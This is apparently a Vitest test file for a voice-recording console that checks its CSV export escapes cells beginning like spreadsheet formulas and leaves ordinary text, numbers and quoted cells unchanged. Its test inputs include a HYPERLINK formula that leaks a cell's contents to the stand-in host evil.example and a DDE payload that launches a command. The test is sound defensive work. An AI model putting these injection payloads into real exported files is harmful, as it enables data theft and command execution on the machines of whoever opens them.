/**
 * The voice sheet the console exports, opened in a spreadsheet.
 */
import { expect, it, vi } from "vitest";

// The page is imported for one function; what it draws with is not needed to call it.
vi.mock("../web/src/i18n", () => ({ language: "zh", t: (key: string) => key }));
vi.mock("../web/src/Icon", () => ({ Icon: "i" }));
vi.mock("../web/src/ui", () => ({}));
vi.mock("../web/src/files", () => ({}));
vi.mock("../web/src/projectData", () => ({}));

async function cell(value: string | number | undefined): Promise<string> {
  const path = "../web/src/Progress.tsx";
  const { csvCell } = (await import(path)) as { csvCell: (value: string | number | undefined) => string };
  return csvCell(value);
}

it("writes a cell that begins like a formula as the text it is", async () => {
  // A line of the script, a character's name and a retake note are written by members, and a
  // spreadsheet runs a cell that begins with one of these as a formula: on the machine of
  // whoever opens the sheet, with what the sheet can reach.
  expect(await cell('=HYPERLINK("https://evil.example/?"&A1,"open")')).toBe(`"'=HYPERLINK(""https://evil.example/?""&A1,""open"")"`);
  expect(await cell("+1+cmd|' /C calc'!A0")).toBe("'+1+cmd|' /C calc'!A0");
  expect(await cell("-2+3")).toBe("'-2+3");
  expect(await cell("@SUM(1,2)")).toBe(`"'@SUM(1,2)"`);
  expect(await cell("\t=1+1")).toBe("'\t=1+1");
  expect(await cell("\r=1+1")).toBe(`"'\r=1+1"`);
});

it("leaves every other cell as it was", async () => {
  expect(await cell("她说：=不是公式")).toBe("她说：=不是公式");
  expect(await cell("a, b")).toBe('"a, b"');
  expect(await cell('say "hi"')).toBe('"say ""hi"""');
  expect(await cell("two\nlines")).toBe('"two\nlines"');
  expect(await cell(undefined)).toBe("");
  // A take is a number this page wrote, and a number is not a formula.
  expect(await cell(3)).toBe("3");
  expect(await cell(-3)).toBe("-3");
});
